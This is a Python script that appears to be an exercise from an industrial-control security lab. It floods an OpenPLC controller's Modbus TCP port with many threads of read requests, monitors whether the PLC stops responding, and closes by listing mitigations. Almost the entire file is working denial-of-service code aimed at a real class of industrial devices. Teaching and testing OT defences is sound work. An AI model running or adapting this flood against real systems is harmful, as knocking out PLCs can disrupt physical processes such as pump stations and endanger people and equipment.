#!/usr/bin/env python3
"""
Lab 6 — Modbus DoS: Oil & Gas Pump Station
Floods OpenPLC with raw Modbus TCP requests using multiple threads.
Demonstrates how unprotected industrial devices are vulnerable to DoS.

Run: python3 scripts/06_dos.py
     python3 scripts/06_dos.py --threads 30 --duration 30
"""
import os, sys, time, socket, threading, argparse
from colorama import Fore, Style, init
init(autoreset=True)

PLC_IP   = os.getenv("PLC_IP",   "192.168.2.10")
PLC_PORT = int(os.getenv("PLC_PORT", "502"))

# Valid Modbus TCP FC3 — Read 10 Holding Registers from addr 0
# MBAP: TID=1, Protocol=0, Length=6, UnitID=1  PDU: FC3, Start=0, Count=10
MODBUS_READ = bytes([
    0x00, 0x01, 0x00, 0x00, 0x00, 0x06,
    0x01, 0x03, 0x00, 0x00, 0x00, 0x0A
])

stop_flag  = threading.Event()
stats      = {"sent": 0, "errors": 0}
stats_lock = threading.Lock()


def flood_worker():
    while not stop_flag.is_set():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect((PLC_IP, PLC_PORT))
            while not stop_flag.is_set():
                s.sendall(MODBUS_READ)
                s.recv(256)
                with stats_lock:
                    stats["sent"] += 1
            s.close()
        except Exception:
            with stats_lock:
                stats["errors"] += 1


def plc_alive():
    try:
        from pymodbus.client import ModbusTcpClient
        c = ModbusTcpClient(PLC_IP, port=PLC_PORT)
        c.timeout = 1
        if c.connect():
            r = c.read_coils(0, 1, slave=1)
            c.close()
            return not r.isError()
        return False
    except Exception:
        return False


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--threads",  type=int, default=20)
    parser.add_argument("--duration", type=int, default=20)
    args = parser.parse_args()

    print(f"\n{Fore.RED}{'='*62}")
    print(f"  Modbus DoS — {PLC_IP}:{PLC_PORT}")
    print(f"  Threads: {args.threads}   Duration: {args.duration}s")
    print(f"{'='*62}{Style.RESET_ALL}\n")

    print(f"{Fore.YELLOW}[*] Pre-attack check:{Style.RESET_ALL}")
    if plc_alive():
        print(f"  {Fore.GREEN}✓ PLC responding{Style.RESET_ALL}")
    else:
        print(f"  {Fore.RED}✗ PLC not responding before attack{Style.RESET_ALL}")
        sys.exit(1)

    print(f"\n{Fore.RED}[*] Starting flood ({args.threads} threads)...{Style.RESET_ALL}")
    threads = [threading.Thread(target=flood_worker, daemon=True) for _ in range(args.threads)]
    for t in threads:
        t.start()

    start = time.time()
    try:
        while time.time() - start < args.duration:
            elapsed = time.time() - start
            rate    = stats["sent"] / max(elapsed, 0.01)
            alive   = plc_alive()
            status  = f"{Fore.GREEN}ALIVE{Style.RESET_ALL}" if alive else f"{Fore.RED}NOT RESPONDING ← impact!{Style.RESET_ALL}"
            print(f"  t={elapsed:5.1f}s  sent={stats['sent']:6d}  rate={rate:6.0f}/s  PLC: {status}      ", end="\r")
            time.sleep(1)
    except KeyboardInterrupt:
        pass

    stop_flag.set()
    elapsed = time.time() - start
    print(f"\n\n{Fore.YELLOW}[*] Results:{Style.RESET_ALL}")
    print(f"    Sent:     {stats['sent']}")
    print(f"    Errors:   {stats['errors']}")
    print(f"    Avg rate: {stats['sent']/max(elapsed,1):.0f} req/s")

    print(f"\n{Fore.YELLOW}[*] Post-attack check:{Style.RESET_ALL}")
    if plc_alive():
        print(f"  {Fore.GREEN}✓ PLC recovered{Style.RESET_ALL}")
    else:
        print(f"  {Fore.RED}✗ PLC still not responding{Style.RESET_ALL}")
        print(f"    Restart: docker compose restart plc")

    print(f"\n  Mitigations:")
    print(f"  • Rate-limit port 502 (iptables / IDS rule)")
    print(f"  • Whitelist only HMI and EWS source IPs")
    print(f"  • Connection limit per source IP")
    print(f"  • Dedicated isolated OT network segment\n")


if __name__ == "__main__":
    main()
